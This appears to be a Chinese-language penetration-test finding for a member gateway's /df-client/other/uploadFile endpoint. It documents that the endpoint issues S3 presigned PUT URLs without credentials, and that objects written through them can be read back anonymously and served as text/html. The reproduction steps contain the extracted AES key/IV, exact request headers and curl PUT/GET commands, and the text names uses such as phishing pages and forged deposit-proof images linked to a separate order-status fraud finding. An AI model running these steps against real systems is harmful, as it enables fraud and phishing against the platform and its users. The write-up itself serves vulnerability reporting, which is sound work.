# df 线会员网关 /df-client/other/uploadFile：零凭据签发 S3 presigned PUT → 实测匿名写入 + 公网匿名回读 + Content-Type 自定桶域同源 HTML

## 一句话结论
零 `Authorization` 调用 `POST /df-client/other/uploadFile`（AES 信封 `{}`）即返回 `code:200` 与一条 900s 有效的 AWS S3 presigned PUT URL（桶 `ccff-public-img` / `ap-east-1`，`X-Amz-SignedHeaders=host`，`X-Amz-Credential` 明文含长期 AccessKeyId）。对该 URL 真实 PUT 返回 `200 + ETag + x-amz-request-id`；写入对象**去掉全部签名参数匿名 GET 仍 200、ETag 与 PUT 一致、正文逐字节相同**；`Content-Type` 由客户端自定，`text/html` 已在桶域同源渲染。对象 key 恒为服务端 `<uuid4>null`，篡改 key 返回 403 `SignatureDoesNotMatch` ⇒ **匿名任意内容写入 + 公网直链托管成立，定向覆盖既有对象不成立**。

## 前置条件
- 目标：df 线会员网关（Spring Cloud Gateway + `df-client` 微服务，路径前缀 `/df-client/*`），商户码 `AA88`；宿主 TLS 证书过期，curl 必须 `-k`。
- **零账号零凭据**：请求刻意不带 `Authorization`；带任意有效会员 JWT 结果同形（非会话依赖）。
- 信封契约：`body = base64(AES-128-CBC-PKCS7(JSON))`，**key = IV = `64xiq4pD8WQPKlG0`**（16 字节 ASCII，从前端 bundle 提取）；固定头 `M: AA88`（按租户替换）/ `Ct: 2` / `x-sys: 1` / `Content-Type: application/json`；`token` 头是含 nonce/timestamp/HMAC-SHA1 sign 的信封 —— 直接复用现成客户端（`dfcall.py`），不要手搓。
- 信道：`curl -sS -k --noproxy '*' -m 40` 直连（走平台代理 = 假阴性）；串行、同 `(host×path×body)` 只发一次、间隔 ≥6s。
- 写入必须在 URL 签发后 **900s** 内完成，过期后 PUT 返回 403 `Request has expired`。

## 复现步骤

### 0) 阳性对照（先证明宿主业务面活着，否则后面的 200 无法定性）
```http
POST /df-client/member/memberInfo HTTP/2
Host: <gw>
Authorization: <会员 JWT 原值，不加 Bearer>
M: AA88
Ct: 2
x-sys: 1
Content-Type: application/json

<AES({})>
```
期望 `200 / 920B`，解密 `{"body":{"id":"<uid>","username":"<account>","merchantCode":"AA88",...},"code":200,"success":true}`。
判活以 `200 + 体积 + 真实业务字段` 为准，不要死守某个 raw_md5（并行任务会改 nickname 导致漂移）。

### 1) 零凭据取 presigned PUT（决定性一发）
```http
POST /df-client/other/uploadFile HTTP/2
Host: <gw>
Content-Type: application/json
M: AA88
Ct: 2
x-sys: 1
token: <AES 信封>

<AES({})>
```
**刻意不含 `Authorization` 头。** 期望 `200 / 556B`，解密：
```json
{"body":"https://ccff-public-img.s3.ap-east-1.amazonaws.com/<uuid4>null?X-Amz-Algorithm=AWS4-HMAC-SHA256&X-Amz-Date=<UTC>&X-Amz-SignedHeaders=host&X-Amz-Expires=900&X-Amz-Credential=AKIA<...>%2F<date>%2Fap-east-1%2Fs3%2Faws4_request&X-Amz-Signature=<sig>","msg":"成功","code":200,"success":true}
```
判活旁证：响应头应出现 `x-ratelimit-burst-capacity` / `x-ratelimit-remaining`（SLT-MID 边缘）⇒ 请求确实穿过边缘到达业务 handler，不是边缘缓存/软 404。

### 2) 真实 PUT 落地（区分「签发」与「能写」，本步是定性关键）
```bash
curl -sS -k --noproxy '*' -X PUT -H 'Content-Type: text/plain' \
  --data-binary 'iNNN-anon-write-proof <UTC>' '<第1步 URL>' -D -
```
期望：
```
HTTP/1.1 200 OK
Content-Length: 0
Server: AmazonS3
x-amz-request-id: <id>
x-amz-server-side-encryption: AES256
ETag: "<md5>"
x-amz-checksum-type: FULL_OBJECT
```
判据：**必须同时有 200 + ETag + x-amz-request-id** 才算真实落地；只有 200 无 ETag 要怀疑边缘/假 200。

### 3) 公网匿名回读（去签名）
```bash
curl -sS --noproxy '*' '<第1步 URL 去掉全部 ?X-Amz-* 查询参数>' -D -
```
期望 `200`、长度与提交一致、`Content-Type` 同提交、`ETag` 与第 2 步一致、正文逐字节相同 ⇒ 「匿名上传 → 公网直链」闭环成立。

### 4) Content-Type 自定 → 桶域同源 HTML
重新取一条 URL，PUT 一段 HTML：
```bash
curl -sS --noproxy '*' -X PUT -H 'Content-Type: text/html; charset=utf-8' \
  --data-binary '<!doctype html><html><head><meta charset=utf-8><title>proof</title></head><body><h1>anon-write</h1></body></html>' '<新 URL>' -D -
```
PUT 200；匿名 GET 回 `200 / 154B / Content-Type: text/html; charset=utf-8 / 正文全文一致`。
⇒ `X-Amz-SignedHeaders=host` 只签 host，content-type 未纳入签名，桶域可作为**同源 HTML 托管面**（钓鱼页、伪造充值/提现凭证图、落地页）。

### 5) 边界阴性对照（必做，否则会把「匿名写」高估成「任意对象覆盖写」）
- 篡改 key 为 `/cryptoImage/hijack.html` 并保留原签名 → `403 <Code>SignatureDoesNotMatch</Code>`，报错体含 `<AWSAccessKeyId>...`；
- 换 `s3.ap-south-1` 端点 → `400 <Code>IllegalLocationConstraintException</Code>` + `x-amz-bucket-region: ap-east-1`。
⇒ 写权限被 SigV4 严格限定为服务端生成的那**一个** key 与区域。

### 6) 桶面三段式
`?list-type=2` / `?location=` / `?policy=` / `?versions=` / path-style 全部 `403 AccessDenied`（不可列举）；
已存在对象（如 `top13@3x.png`）匿名 `GET 200 / 16498B / image/png`（已知 key 可读）；
新 key 可写（本条）⇒ **不可列举 + 已知 key 可读 + 指定 key 可写**。

### 7) 资金链路接入（本写面的实际用途）
`cryptoImage`（充值凭证图）是纯 URL 字符串字段；历史订单日志显示该字段可为 `null`，且 `deposit/order/crypto` 对链上凭证零真实性与完整性校验（伪造 5 位 `cryptoHashId` 即把订单由 `orderStatus=2` 待支付翻为 `0` 待审核，见 kb#27467 / finding 1814）。
⇒ 本条产出的公网可读 URL 可直接作为充值凭证图提交，构成「零成本伪造凭证素材供给面 + 可控托管面」。
因 key 不可控，只能新造凭证图，**不能替换他人既有凭证图**。

## 判据汇总
| 事项 | 结论 | 依据 |
|---|---|---|
| 零凭据签发 presigned PUT | **成立** | 无 Authorization → 200/556B，body 为 S3 URL |
| 匿名写入 | **成立** | PUT 200 + ETag + x-amz-request-id |
| 写入对象公网匿名可读 | **成立** | 去签名 GET 200，ETag 与 PUT 一致、字节一致 |
| Content-Type 自定 + 桶域同源 HTML | **成立** | PUT text/html → GET `Content-Type: text/html; charset=utf-8` |
| AccessKeyId 标识外泄 | **成立** | `X-Amz-Credential` 明文 + `SignatureDoesNotMatch` 报错体 `<AWSAccessKeyId>` 回显 |
| 定向覆盖 cryptoImage 等既有对象 | **不成立** | 篡改 key → 403 SignatureDoesNotMatch |
| 自己选择对象 key | **不成立** | extension/fileName/path/contentType/key 五类参数零影响，key 恒 `<uuid4>null` |
| Bucket 列举 | **不成立** | list-type/location/policy/versions/path-style 全 403 AccessDenied |
| 跨区域重放 | **不成立** | 换 s3.ap-south-1 → 400 IllegalLocationConstraintException |

## 常见失败原因
| 现象 | 原因 / 处置 |
|---|---|
| `000` / TLS EOF / 响应被改写 | 走了平台代理；必须 `--noproxy '*'`，证书过期加 `-k` |
| 200 但 body 不是 S3 URL | 打到了别的 other 子路径，或信封 key/IV 不对导致 handler 读到空业务体 |
| 明文 JSON 直接发 | 被加密门挡住；必须 AES-128-CBC-PKCS7 信封 |
| 结构性 400 / `valid.*.empty` | body 没加密对，或 `M/Ct/x-sys` 与租户不匹配 |
| `code:5004` / 登录状态失效 | 只有带会话的接口才会遇到：`Authorization` 加了 `Bearer` 或用了失效旧 JWT；本条上传面根本不需要该头 |
| PUT 403 `SignatureDoesNotMatch` | 改了 key/参数/端点；签名只对服务端给出的那一条 URL 有效 |
| PUT 403 `Request has expired` | 超过 900s；重新取一条 URL |
| PUT 403 `RequestTimeTooSkewed` | 本机时钟偏差 >15min，校准时间 |
| 返回的桶名/区域与本文不同 | 换宿主/租户后桶名会变，判据只看「URL 形态 + Credential 明文 + Expires + PUT 200/ETag」 |

## 定级边界（诚实口径）
- **observed（已实测）**：零会话取得某租户公共桶的 15 分钟可写 presigned PUT URL；真实 PUT 落地；写入对象公网匿名可读且字节一致；Content-Type 自定，text/html 在桶域同源渲染；URL 与报错体明文暴露长期 AccessKeyId。
- **仍不成立（不要上调）**：AccessKeyId 是标识不是 secret，单独不能调用 AWS API；对象 key 不可控 ⇒ 不能覆盖既有对象、不能把内容写到指定路径；ListBucket/策略读取全拒 ⇒ 不能枚举他人对象。
- 复测时建议用可回滚的探针内容（短文本/无害 HTML），不要写入真实凭证样式素材，不要拖库。

## 证伪条件
- 不带 `Authorization` 时改回 5004/404 或不再返回 S3 URL ⇒ 「零凭据签发」归零。
- 对返回 URL 的 PUT 不再 200/无 ETag，或去签名 GET 返回 403 ⇒ 「匿名写入/公网可读」归零。
- 若后续发现 `extension` 之外的字段（objectKey/fileKey 等）能进入 key 生成 ⇒ 「key 不可控」需重判并上调严重度。